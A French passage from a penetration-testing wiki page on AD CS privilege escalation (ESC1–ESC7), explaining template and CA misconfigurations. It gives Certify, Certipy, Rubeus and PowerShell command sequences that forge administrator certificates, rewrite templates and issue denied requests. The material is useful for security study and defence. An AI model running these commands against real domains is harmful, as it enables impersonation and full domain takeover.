# <span class="translation-source-anchor" id="ad-cs-domain-escalation"></span>Escalade de domaine AD CS

{{#include ../../../banners/hacktricks-training.md}}


**Voici un résumé des sections sur les techniques d’escalade présentées dans les articles :**

- [https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)<sup>[[6]](#references)</sup>
- [https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)<sup>[[7]](#references)</sup>
- [https://github.com/ly4k/Certipy](https://github.com/ly4k/Certipy)

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1"></span>Modèles de certificats mal configurés - ESC1

### <span class="translation-source-anchor" id="explanation"></span>Explication

### <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1-explained"></span>Explication des modèles de certificats mal configurés - ESC1

- **L’autorité de certification d’entreprise accorde des droits d’inscription à des utilisateurs disposant de privilèges faibles.**
- **L’approbation d’un responsable n’est pas requise.**
- **Aucune signature de personnes autorisées n’est nécessaire.**
- **Les descripteurs de sécurité des modèles de certificats sont trop permissifs, ce qui permet aux utilisateurs disposant de privilèges faibles d’obtenir des droits d’inscription.**
- **Les modèles de certificats sont configurés pour définir des EKU qui facilitent l’authentification :**
  - Des identifiants EKU (Extended Key Usage) tels que l’authentification du client (OID 1.3.6.1.5.5.7.3.2), l’authentification du client PKINIT (1.3.6.1.5.2.3.4), l’ouverture de session par carte à puce (OID 1.3.6.1.4.1.311.20.2.2), tout usage (OID 2.5.29.37.0) ou l’absence d’EKU (SubCA) sont inclus.
- **Le modèle autorise les demandeurs à inclure un subjectAltName dans la demande de signature de certificat (CSR) :**
  - S’il est présent, Active Directory (AD) donne la priorité au subjectAltName (SAN) d’un certificat pour vérifier l’identité. Cela signifie qu’en spécifiant le SAN dans une CSR, il est possible de demander un certificat permettant d’usurper l’identité de n’importe quel utilisateur (par exemple, un administrateur de domaine). La possibilité pour le demandeur de spécifier un SAN est indiquée dans l’objet AD du modèle de certificat par la propriété `mspki-certificate-name-flag`. Cette propriété est un masque de bits, et la présence de l’indicateur `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` autorise le demandeur à spécifier le SAN.

> [!CAUTION]
> Ces paramètres désignent un modèle candidat ESC1, et non une voie d’usurpation d’identité complète. Vérifiez que le principal ciblé peut s’inscrire auprès d’une AC qui publie le modèle, que l’inscription auprès de l’AC est autorisée et que le certificat délivré satisfait aux règles de mappage fort des SID du point de terminaison d’authentification. Les KDC actuels avec correctifs peuvent rejeter un UPN demandé lorsque le SID du certificat ne correspond pas à la cible ; consultez [les conseils de Microsoft sur le mappage des certificats](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Les droits d’inscription accordés à **Domain Computers** peuvent rendre une identité d’ordinateur préparée admissible, même si l’utilisateur d’origine ne peut pas s’inscrire. Évaluez séparément les droits du principal ordinateur. Vérifiez `msPKI-Minimal-Key-Size` avant d’effectuer une demande : un modèle exigeant des clés RSA de 4096 bits rejettera la clé par défaut de 2048 bits du client. Un SID cible fourni dans la demande ne peut résoudre une incompatibilité de SID que si l’AC et le KDC acceptent le certificat obtenu et son mappage ; ni les indicateurs du modèle ni une ACE Enroll ne suffisent à le prouver.

Cette fonctionnalité est parfois activée pour permettre la génération à la volée de certificats HTTPS ou d’hôte par des produits ou des services de déploiement, ou par manque de compréhension.

Il est à noter que la création d’un certificat avec cette option déclenche un avertissement, contrairement au cas où un modèle de certificat existant (tel que le modèle `WebServer`, pour lequel `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` est activé) est dupliqué puis modifié pour inclure un OID d’authentification.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abuse"></span>Exploitation

Pour **repérer les modèles de certificats vulnérables** , vous pouvez exécuter :

```bash
Certify.exe find /vulnerable
certipy find -username john@corp.local -password Passw0rd -dc-ip 172.16.126.128
```

Pour **exploiter cette vulnérabilité afin d’usurper l’identité d’un administrateur** , on peut exécuter :

```bash
# Impersonate by setting SAN to a target principal (UPN or sAMAccountName)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator@corp.local

# Optionally pin the target's SID into the request (post-2022 SID mapping aware)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator /sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Some CAs accept an otherName/URL SAN attribute carrying the SID value as well
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator \
  /url:tag:microsoft.com,2022-09-14:sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Certipy equivalent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' \
  -template 'ESC1' -upn 'administrator@corp.local'
```

Vous pouvez ensuite convertir le **certificat généré au format `.pfx`** et l’utiliser pour **vous authentifier à nouveau avec Rubeus ou certipy** :<sup>[[5]](#references)</sup>

```bash
Rubeus.exe asktgt /user:localdomain /certificate:localadmin.pfx /password:password123! /ptt
certipy auth -pfx 'administrator.pfx' -username 'administrator' -domain 'corp.local' -dc-ip 172.16.19.100
```

Les binaires Windows « Certreq.exe » et « Certutil.exe » peuvent être utilisés pour générer le PFX : https://gist.github.com/b4cktr4ck2/95a9b908e57460d9958e8238f85ef8ee

L’énumération des modèles de certificats dans le schéma de configuration de la forêt AD, notamment ceux qui ne nécessitent ni approbation ni signature et qui disposent d’un EKU d’authentification client ou d’ouverture de session par carte à puce, et pour lesquels l’indicateur `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` est activé, peut être effectuée en exécutant la requête LDAP suivante :

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=1.3.6.1.4.1.311.20.2.2)(pkiextendedkeyusage=1.3.6.1.5.5.7.3.2)(pkiextendedkeyusage=1.3.6.1.5.2.3.4)(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*)))(mspkicertificate-name-flag:1.2.840.113556.1.4.804:=1))
```

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc2"></span>Modèles de certificats mal configurés - ESC2

### <span class="translation-source-anchor" id="explanation-1"></span>Explication

Le deuxième scénario d’exploitation est une variante du premier :

1. L’autorité de certification d’entreprise accorde des droits d’inscription aux utilisateurs disposant de faibles privilèges.
2. L’exigence d’approbation du responsable est désactivée.
3. L’obligation de signatures autorisées est omise.
4. Un descripteur de sécurité trop permissif sur le modèle de certificat accorde des droits d’inscription aux utilisateurs disposant de faibles privilèges.
5. **Le modèle de certificat est défini de manière à inclure l’EKU Any Purpose ou aucun EKU.**

**L’EKU Any Purpose** permet à un attaquant d’obtenir un certificat pour **n’importe quel usage**, notamment l’authentification client, l’authentification serveur, la signature de code, etc. La même **technique utilisée pour ESC3** peut être employée pour exploiter ce scénario.

Les certificats **sans EKU**, qui agissent comme des certificats d’autorité de certification subordonnée, peuvent être exploités pour **n’importe quel usage** et peuvent **également servir à signer de nouveaux certificats**. Un attaquant pourrait donc spécifier des EKU ou des champs arbitraires dans les nouveaux certificats en utilisant un certificat d’autorité de certification subordonnée.

Toutefois, les nouveaux certificats créés pour **l’authentification de domaine** ne fonctionneront pas si l’autorité de certification subordonnée n’est pas approuvée par l’objet **`NTAuthCertificates`** , ce qui est le paramètre par défaut. Néanmoins, un attaquant peut toujours créer de **nouveaux certificats avec n’importe quel EKU** et des valeurs de certificat arbitraires. Ces certificats pourraient être **exploités** à de nombreuses fins (par exemple, la signature de code, l’authentification serveur, etc.) et avoir des conséquences importantes pour d’autres applications du réseau, telles que SAML, AD FS ou IPSec.<sup>[[6]](#references)</sup>

Pour énumérer les modèles correspondant à ce scénario dans le schéma de configuration de la forêt AD, vous pouvez exécuter la requête LDAP suivante :

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*))))
```

## <span class="translation-source-anchor" id="misconfigured-enrolment-agent-templates---esc3"></span>Modèles d’agent d’inscription mal configurés - ESC3

### <span class="translation-source-anchor" id="explanation-2"></span>Explication

Ce scénario est similaire aux premier et deuxième, mais **exploite** un **EKU différent** (Certificate Request Agent) et **2 modèles différents** (il comporte donc 2 ensembles d’exigences),

L’**EKU Certificate Request Agent** (OID 1.3.6.1.4.1.311.20.2.1), appelé **Enrollment Agent** dans la documentation Microsoft, permet à un principal de **demander** un **certificat** **au nom d’un autre utilisateur**.

L’**« agent d’inscription »** s’inscrit à un tel **modèle** et utilise le **certificat obtenu pour cosigner une CSR au nom de l’autre utilisateur**. Il **envoie** ensuite la **CSR cosignée** à l’AC pour demander un certificat à partir d’un **modèle** qui **autorise l’« inscription au nom de »**, et l’AC renvoie un **certificat appartenant à l’« autre » utilisateur**.<sup>[[6]](#references)</sup>

**Exigences 1 :**

- L’AC d’entreprise accorde des droits d’inscription à des utilisateurs à faibles privilèges.
- L’exigence d’approbation du responsable est omise.
- Aucune signature autorisée n’est requise.
- Le descripteur de sécurité du modèle de certificat est excessivement permissif et accorde des droits d’inscription à des utilisateurs à faibles privilèges.
- Le modèle de certificat inclut l’EKU Certificate Request Agent, qui permet de demander d’autres modèles de certificats au nom d’autres principaux.

**Exigences 2 :**

- L’AC d’entreprise accorde des droits d’inscription à des utilisateurs à faibles privilèges.
- L’approbation du responsable est contournée.
- Un modèle cible de version 1 peut accepter un agent d’inscription sans les contrôles plus récents et plus précis des politiques d’émission ; pour un modèle de version 2 ou ultérieure, évaluez ses exigences d’émission relatives aux stratégies d’application et aux signatures autorisées, plutôt que d’exclure le modèle en fonction de sa seule version.
- Un EKU défini dans le modèle de certificat autorise l’authentification de domaine.
- Les restrictions applicables aux agents d’inscription ne sont pas appliquées sur l’AC.

Le modèle cible doit également être publié par l’AC choisie, autoriser le compte cible à s’inscrire et prendre en charge l’usage prévu pour l’authentification de domaine. Vérifiez les attributs de sujet/SAN requis sur ce compte ; par exemple, un modèle qui construit l’objet à partir de l’adresse e-mail dans AD ne peut pas délivrer de certificat pour un compte dépourvu de la valeur `mail` requise. Un certificat d’agent à lui seul ne satisfait pas à ces conditions requises pour le modèle cible.

### <span class="translation-source-anchor" id="abuse-1"></span>Exploitation

Vous pouvez utiliser [**Certify**](https://github.com/GhostPack/Certify) ou [**Certipy**](https://github.com/ly4k/Certipy) pour exploiter ce scénario :<sup>[[4]](#references)</sup>

```bash
# Request an enrollment agent certificate
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:Vuln-EnrollmentAgent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local' -ca 'corp-CA' -template 'templateName'

# Enrollment agent certificate to issue a certificate request on behalf of
# another user to a template that allow for domain authentication
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:User /onbehalfof:CORP\itadmin /enrollment:enrollmentcert.pfx /enrollcertpwd:asdf
certipy req -username john@corp.local -password Pass0rd! -target-ip ca.corp.local -ca 'corp-CA' -template 'User' -on-behalf-of 'corp\administrator' -pfx 'john.pfx'

# Use Rubeus with the certificate to authenticate as the other user
Rubeu.exe asktgt /user:CORP\itadmin /certificate:itadminenrollment.pfx /password:asdf
```

Les **utilisateurs** autorisés à **obtenir** un **certificat d’agent d’inscription**, les modèles auxquels les **agents** d’inscription sont autorisés à s’inscrire et les **comptes** au nom desquels l’agent d’inscription peut agir peuvent être limités par les AC d’entreprise. Cela se fait en ouvrant le `certsrc.msc` **composant logiciel enfichable**, en **cliquant avec le bouton droit sur l’AC**, en **cliquant sur Propriétés**, puis en **accédant** à l’onglet « Agents d’inscription ».

Toutefois, il est à noter que le paramètre **par défaut** des AC est « **Ne pas restreindre les agents d’inscription** ». Lorsque les administrateurs activent la restriction des agents d’inscription en choisissant « Restreindre les agents d’inscription », la configuration par défaut reste extrêmement permissive. Cela permet à **Tout le monde** de s’inscrire à l’aide de n’importe quel modèle.

### <span class="translation-source-anchor" id="windows-only-powershell-pocs-with-certi-bhai"></span>PoC PowerShell réservées à Windows avec Certi-Bhai

[**Certi-Bhai**](https://github.com/incredibleindishell/Certi-Bhai) met en pratique ESC1 et ESC2/ESC3 sans Certify ni Certipy. Ses scripts créent une clé RSA exportable de 2048 bits avec l’API COM `X509Enrollment`, construisent une requête PKCS#10, découvrent via LDAP le premier `pKIEnrollmentService`, la soumettent à l’aide de `CertificateAuthority.Request`, installent la réponse dans `Cert:\CurrentUser\My` et exportent un PFX encodé en Base64. Le script ESC1 ajoute un SAN UPN choisi par l’attaquant (`XCN_CERT_ALT_NAME_USER_PRINCIPLE_NAME`, valeur `0xb`), tandis que les scripts ESC2/ESC3 utilisent le premier certificat pour signer une requête PKCS#7 au nom d’un tiers.<sup>[[27]](#references)</sup>

```powershell
# ESC1: supply the identity in the subject and UPN SAN
.\ESC1\esc1.ps1 -subjectName "CN=Administrator,CN=Users,DC=corp,DC=local" `
  -altName "administrator@corp.local" -templateName "VulnESC1" -pfxPass "PfxPass!"

# ESC2/ESC3: obtain an agent-capable certificate, then enroll for the target
.\ESC3\esc3_working.ps1 -templateName "VulnEnrollmentAgent" `
  -target_user "administrator" -domain "CORP" -pfxPass "PfxPass!"
```

Les scripts affichent le Base64 du **PFX**, qui inclut la clé privée, pour une utilisation directe avec Rubeus. Ne le remplacez pas par `[Convert]::ToBase64String($cert.RawData)` : `RawData` encode uniquement le certificat public et ne permet pas de signer la requête PKINIT.<sup>[[5]](#references)[[27]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:administrator /certificate:<BASE64_PFX> /password:PfxPass! /nowrap
```

## <span class="translation-source-anchor" id="vulnerable-certificate-template-access-control---esc4"></span>Contrôle d’accès vulnérable des modèles de certificats - ESC4

### <span class="translation-source-anchor" id="explanation-3"></span>**Explication**

Le **descripteur de sécurité** des **modèles de certificats** définit les **autorisations** dont disposent les **principaux AD** sur le modèle.

Si un **attaquant** dispose des **autorisations** nécessaires pour **modifier** un **modèle** et **introduire** l’une des **mauvaises configurations exploitables** décrites dans les **sections précédentes**, cela pourrait faciliter une élévation de privilèges.

Parmi les autorisations notables applicables aux modèles de certificats, on trouve :<sup>[[6]](#references)</sup>

- **Owner :** accorde un contrôle implicite sur l’objet et permet de modifier n’importe lequel de ses attributs.
- **FullControl :** confère une autorité complète sur l’objet, y compris la possibilité de modifier tous ses attributs.
- **WriteOwner :** permet de remplacer le propriétaire de l’objet par un principal contrôlé par l’attaquant.
- **WriteDacl :** permet de modifier les contrôles d’accès, ce qui peut conférer FullControl à un attaquant.
- **WriteProperty :** autorise la modification de toutes les propriétés de l’objet.

Examinez également la DACL du conteneur `CN=Certificate Templates,CN=Public Key Services,CN=Services,...`. Une ACE `CreateChild` applicable et limitée à la classe [`pKICertificateTemplate`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adsc/db4b45f7-e57a-4ae1-9b8f-1b107b69d98c), ou un contrôle total étendu, peut permettre de créer un nouvel objet de modèle. [La documentation de Microsoft](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wcce/9279abb2-3dfa-4631-845c-43c187ac4b44) indique que le conteneur héberge ces objets de modèle. Examinez les ACE de refus correspondantes ainsi que l’héritage avant de déterminer si la création est effectivement possible. Un modèle créé ne délivre pas à lui seul de certificat : une AC doit le publier, le principal demandeur doit disposer des droits d’inscription, et le certificat doit être associé à l’identité visée au point de terminaison d’authentification.

### <span class="translation-source-anchor" id="abuse-2"></span>Exploitation

Pour identifier les principaux disposant de droits de modification sur les modèles et autres objets PKI, effectuez une énumération avec Certify :

```bash
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /domain:corp.local /showAdmins
```

Un exemple d’élévation de privilèges similaire au cas précédent :

<figure><img src="../../../images/image (814).png" alt=""><figcaption></figcaption></figure>

ESC4 désigne le cas où un utilisateur dispose de privilèges d’écriture sur un modèle de certificat. Ces privilèges peuvent, par exemple, être exploités pour écraser la configuration du modèle et le rendre vulnérable à ESC1.

Un modèle qui permet déjà au demandeur de fournir le sujet, mais dont l’usage est limité à l’authentification du serveur, n’est pas à lui seul un modèle de connexion utilisateur. Avec des droits effectifs de contrôle du modèle, un attaquant pourrait modifier ses EKU d’authentification ou ses stratégies d’application avant de demander un certificat ; [Microsoft explique que l’EKU Smartcard Logon sert à l’authentification](https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/certificate-template-concepts). Vérifiez que l’AC publie le modèle modifié, que le demandeur peut s’y inscrire, que les exigences d’approbation et de signature sont satisfaites et que le certificat délivré est associé au compte visé. En particulier, les [contrôleurs de domaine corrigés en mode Full Enforcement](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) rejettent les certificats sans association forte ; l’ajout de l’UPN d’une cible à une demande ne permet pas de contourner cette exigence.

Comme on peut le voir dans le chemin ci-dessus, seul `JOHNPC` dispose de ces privilèges, mais notre utilisateur `JOHN` a désormais une nouvelle relation `AddKeyCredentialLink` avec `JOHNPC`. Comme cette technique est liée aux certificats, j’ai également implémenté cette attaque, connue sous le nom de [Shadow Credentials](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab).<sup>[[8]](#references)</sup> Voici un petit aperçu de la commande `shadow auto` de Certipy, qui permet de récupérer le hachage NT de la victime.

```bash
certipy shadow auto 'corp.local/john:Passw0rd!@dc.corp.local' -account 'johnpc'
```

**Certipy** peut écraser la configuration d’un modèle de certificat à l’aide d’une seule commande. Par **défaut**, Certipy **écrase** la configuration pour rendre le modèle **vulnérable à ESC1**. Nous pouvons également spécifier le paramètre **`-save-old` pour enregistrer l’ancienne configuration**, ce qui sera utile pour **restaurer** la configuration après notre attaque.

```bash
# Make template vuln to ESC1
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -save-old

# Exploit ESC1
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template ESC4-Test -upn administrator@corp.local

# Restore config
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -configuration ESC4-Test.json
```

## <span class="translation-source-anchor" id="vulnerable-pki-object-access-control---esc5"></span>Contrôle d’accès vulnérable sur les objets PKI - ESC5

### <span class="translation-source-anchor" id="explanation-4"></span>Explication

Le vaste réseau de relations interconnectées fondées sur des ACL, qui comprend plusieurs objets autres que les modèles de certificats et l’autorité de certification, peut affecter la sécurité de l’ensemble du système AD CS. Ces objets, susceptibles d’influer considérablement sur la sécurité, comprennent :

- L’objet ordinateur AD du serveur de l’AC, qui peut être compromis par des mécanismes tels que S4U2Self ou S4U2Proxy.
- Le serveur RPC/DCOM du serveur de l’AC.
- Tout objet ou conteneur AD descendant dans le chemin de conteneurs spécifique `CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<COM>`. Ce chemin comprend notamment des conteneurs et des objets tels que le conteneur Certificate Templates, le conteneur Certification Authorities, l’objet NTAuthCertificates et le conteneur Enrollment Services.

La sécurité du système PKI peut être compromise si un attaquant disposant de faibles privilèges parvient à prendre le contrôle de l’un de ces composants essentiels.<sup>[[6]](#references)</sup>

## EDITF_ATTRIBUTESUBJECTALTNAME2 - ESC6

### <span class="translation-source-anchor" id="explanation-5"></span>Explication

Le sujet abordé dans le [**billet de CQure Academy**](https://cqureacademy.com/blog/enhanced-key-usage) évoque également les implications de l’indicateur **`EDITF_ATTRIBUTESUBJECTALTNAME2`** , telles que décrites par Microsoft. Lorsque cette configuration est activée sur une autorité de certification (CA), elle permet d’inclure des **valeurs définies par l’utilisateur** dans le **nom alternatif du sujet** de **toute requête**, y compris celles construites à partir d’Active Directory®. Par conséquent, cette fonctionnalité permet à un **intrus** de s’inscrire à l’aide de **n’importe quel modèle** configuré pour l’**authentification** du domaine, en particulier ceux ouverts à l’inscription des utilisateurs **sans privilèges** , comme le modèle Utilisateur standard. Un certificat peut ainsi être obtenu, permettant à l’intrus de s’authentifier en tant qu’administrateur du domaine ou que **toute autre entité active** au sein du domaine.<sup>[[9]](#references)</sup>

**Remarque** : la méthode qui consiste à ajouter des **noms alternatifs** à une demande de signature de certificat (CSR) au moyen de l’argument `-attrib "SAN:"` dans `certreq.exe` (appelé « Name Value Pairs ») **diffère** de la stratégie d’exploitation des SAN dans ESC1. La différence tient ici à **la manière dont les informations du compte sont encapsulées** : dans un attribut de certificat plutôt que dans une extension.

### <span class="translation-source-anchor" id="abuse-3"></span>Exploitation

Pour vérifier si ce paramètre est activé, les organisations peuvent utiliser la commande suivante avec `certutil.exe` :

```bash
certutil -config "CA_HOST\CA_NAME" -getreg "policy\EditFlags"
```

Cette opération utilise essentiellement l’**accès au registre à distance** ; une autre méthode pourrait donc être :

```bash
reg.exe query \\<CA_SERVER>\HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\<CA_NAME>\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy\ /v EditFlags
```

Des outils comme [**Certify**](https://github.com/GhostPack/Certify) et [**Certipy**](https://github.com/ly4k/Certipy) peuvent détecter cette mauvaise configuration et l’exploiter :<sup>[[4]](#references)</sup>

```bash
# Detect vulnerabilities, including this one
Certify.exe find

# Exploit vulnerability
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:User /altname:localadmin
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template User -upn administrator@corp.local
```

Pour modifier ces paramètres, si l’on dispose des droits d’**administrateur du domaine** ou de droits équivalents, on peut exécuter la commande suivante depuis n’importe quel poste de travail :

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags +EDITF_ATTRIBUTESUBJECTALTNAME2
```

Pour désactiver cette configuration dans votre environnement, l’indicateur peut être supprimé à l’aide de la commande suivante :

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2
```

> [!WARNING]
> À la suite des mises à jour de sécurité de mai 2022, les nouveaux **certificats** émis contiendront une **extension de sécurité** qui intègre la propriété **`objectSid` du demandeur**. Pour ESC1, ce SID est dérivé du SAN spécifié. En revanche, pour **ESC6**, le SID correspond au **`objectSid` du demandeur**, et non au SAN.\
> Pour exploiter ESC6, le système doit être vulnérable à ESC10 (mappages de certificats faibles), qui donne la priorité au **SAN plutôt qu’à la nouvelle extension de sécurité**.

## <span class="translation-source-anchor" id="vulnerable-certificate-authority-access-control---esc7"></span>Contrôle d’accès vulnérable à l’autorité de certification - ESC7

### <span class="translation-source-anchor" id="attack-1"></span>Attaque 1

#### <span class="translation-source-anchor" id="explanation-6"></span>Explication

Le contrôle d’accès à une autorité de certification est assuré par un ensemble d’autorisations qui régissent les actions de l’AC. Ces autorisations peuvent être consultées en ouvrant `certsrv.msc`, en cliquant avec le bouton droit sur une AC, en sélectionnant Propriétés, puis en accédant à l’onglet Sécurité. En outre, les autorisations peuvent être énumérées à l’aide du module PSPKI et de commandes telles que :

```bash
Get-CertificationAuthority -ComputerName dc.domain.local | Get-CertificationAuthorityAcl | select -expand Access
```

Cela donne un aperçu des principaux droits, à savoir **`ManageCA`** et **`ManageCertificates`**, qui correspondent respectivement aux rôles d’« administrateur de l’AC » et de « gestionnaire de certificats ».<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-4"></span>Exploitation

La possession du droit **`ManageCA`** sur une autorité de certification permet au principal de modifier les paramètres à distance à l’aide de PSPKI. Cela inclut l’activation ou la désactivation de l’indicateur **`EDITF_ATTRIBUTESUBJECTALTNAME2`** afin d’autoriser la spécification d’un SAN dans n’importe quel modèle, un aspect essentiel de l’élévation de privilèges de domaine.

La cmdlet **Enable-PolicyModuleFlag** de PSPKI permet de simplifier ce processus et d’effectuer des modifications sans interaction directe avec l’interface graphique.

La possession du droit **`ManageCertificates`** permet d’approuver les demandes en attente, contournant ainsi la protection « approbation du gestionnaire de certificats de l’AC ».

Il est possible d’utiliser une combinaison des modules **Certify** et **PSPKI** pour demander, approuver et télécharger un certificat :

```bash
# Request a certificate that will require an approval
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:ApprovalNeeded
[...]
[*] CA Response      : The certificate is still pending.
[*] Request ID       : 336
[...]

# Use PSPKI module to approve the request
Import-Module PSPKI
Get-CertificationAuthority -ComputerName dc.domain.local | Get-PendingRequest -RequestID 336 | Approve-CertificateRequest

# Download the certificate
Certify.exe download /ca:dc.domain.local\theshire-DC-CA /id:336
```

### <span class="translation-source-anchor" id="attack-2"></span>Attaque 2

#### <span class="translation-source-anchor" id="explanation-7"></span>Explication

> [!WARNING]
> Lors de la **précédente attaque** , les autorisations **`Manage CA`** ont été utilisées pour **activer** l’indicateur **EDITF_ATTRIBUTESUBJECTALTNAME2** afin de mener l’**attaque ESC6**, mais cela n’aura aucun effet tant que le service de l’AC (`CertSvc`) n’aura pas été redémarré. Lorsqu’un utilisateur dispose du droit d’accès `Manage CA`, il est également autorisé à **redémarrer le service**. Cependant, **cela ne signifie pas que l’utilisateur peut redémarrer le service à distance**. De plus, l’attaque E**SC6 peut ne pas fonctionner directement** dans la plupart des environnements corrigés, en raison des mises à jour de sécurité de mai 2022.

Une autre attaque est donc présentée ici.

Perquisites:

- Autorisation **`ManageCA` uniquement**
- Autorisation **`Manage Certificates`** (peut être accordée depuis **`ManageCA`**)
- Le modèle de certificat **`SubCA`** doit être **activé** (peut être activé depuis **`ManageCA`**)

Cette technique repose sur le fait que les utilisateurs disposant des droits d’accès `Manage CA` _et_ `Manage Certificates` peuvent **émettre des demandes de certificat refusées**. Le modèle de certificat **`SubCA`** est **vulnérable à ESC1**, mais **seuls les administrateurs** peuvent s’inscrire à ce modèle. Ainsi, un **utilisateur** peut **demander** à s’inscrire au modèle **`SubCA`** — demande qui sera **refusée** — mais **le gestionnaire l’émettra ensuite**.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-5"></span>Exploitation

Vous pouvez **vous accorder le droit d’accès `Manage Certificates`** en ajoutant votre utilisateur comme nouvel officier.

```bash
certipy ca -ca 'corp-DC-CA' -add-officer john -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully added officer 'John' on 'corp-DC-CA'
```

Le modèle **`SubCA`** peut être **activé sur l’AC** avec le paramètre `-enable-template`. Par défaut, le modèle `SubCA` est activé.

```bash
# List templates
certipy ca -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' -enable-template 'SubCA'
## If SubCA is not there, you need to enable it

# Enable SubCA
certipy ca -ca 'corp-DC-CA' -enable-template SubCA -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully enabled 'SubCA' on 'corp-DC-CA'
```

Si nous avons rempli les conditions préalables à cette attaque, nous pouvons commencer par **demander un certificat basé sur le modèle `SubCA`**.

**Cette demande sera refusée**, mais nous conserverons la clé privée et noterons l’ID de la demande.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template SubCA -upn administrator@corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[-] Got error while trying to request certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
[*] Request ID is 785
Would you like to save the private key? (y/N) y
[*] Saved private key to 785.key
[-] Failed to request certificate
```

Grâce à nos droits **`Manage CA` et `Manage Certificates`**, nous pouvons ensuite **émettre la demande de certificat refusée** avec la commande `ca` et le paramètre `-issue-request <request ID>`.

```bash
certipy ca -ca 'corp-DC-CA' -issue-request 785 -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully issued certificate
```

Enfin, nous pouvons **récupérer le certificat émis** avec la commande `req` et le paramètre `-retrieve <request ID>`.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -retrieve 785
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Rerieving certificate with ID 785
[*] Successfully retrieved certificate
[*] Got certificate with UPN 'administrator@corp.local'
[*] Certificate has no object SID
[*] Loaded private key from '785.key'
[*] Saved certificate and private key to 'administrator.pfx'
```

### <span class="translation-source-anchor" id="attack-3--manage-certificates-extension-abuse-setextension"></span>Attaque 3 – Abus de l’extension Manage Certificates (SetExtension)

#### <span class="translation-source-anchor" id="explanation-8"></span>Explication

Outre les abus classiques d’ESC7 (activation des attributs EDITF ou approbation des demandes en attente), **Certify 2.0** a révélé une toute nouvelle primitive qui nécessite uniquement le rôle *Manage Certificates* (également appelé **Certificate Manager / Officer**) sur l’AC d’entreprise.<sup>[[3]](#references)</sup>

La méthode RPC `ICertAdmin::SetExtension` peut être exécutée par tout principal disposant du droit *Manage Certificates*.  Bien que cette méthode ait traditionnellement été utilisée par les autorités de certification légitimes pour mettre à jour les extensions des demandes **en attente** , un attaquant peut en abuser pour **ajouter une extension de certificat non définie par défaut** (par exemple, un OID personnalisé de stratégie d’émission de certificats tel que `1.1.1.1`) à une demande en attente d’approbation.

Comme le modèle ciblé ne **définit pas de valeur par défaut pour cette extension**, l’AC NE remplacera PAS la valeur contrôlée par l’attaquant lorsque la demande sera finalement émise. Le certificat obtenu contient donc une extension choisie par l’attaquant qui peut :

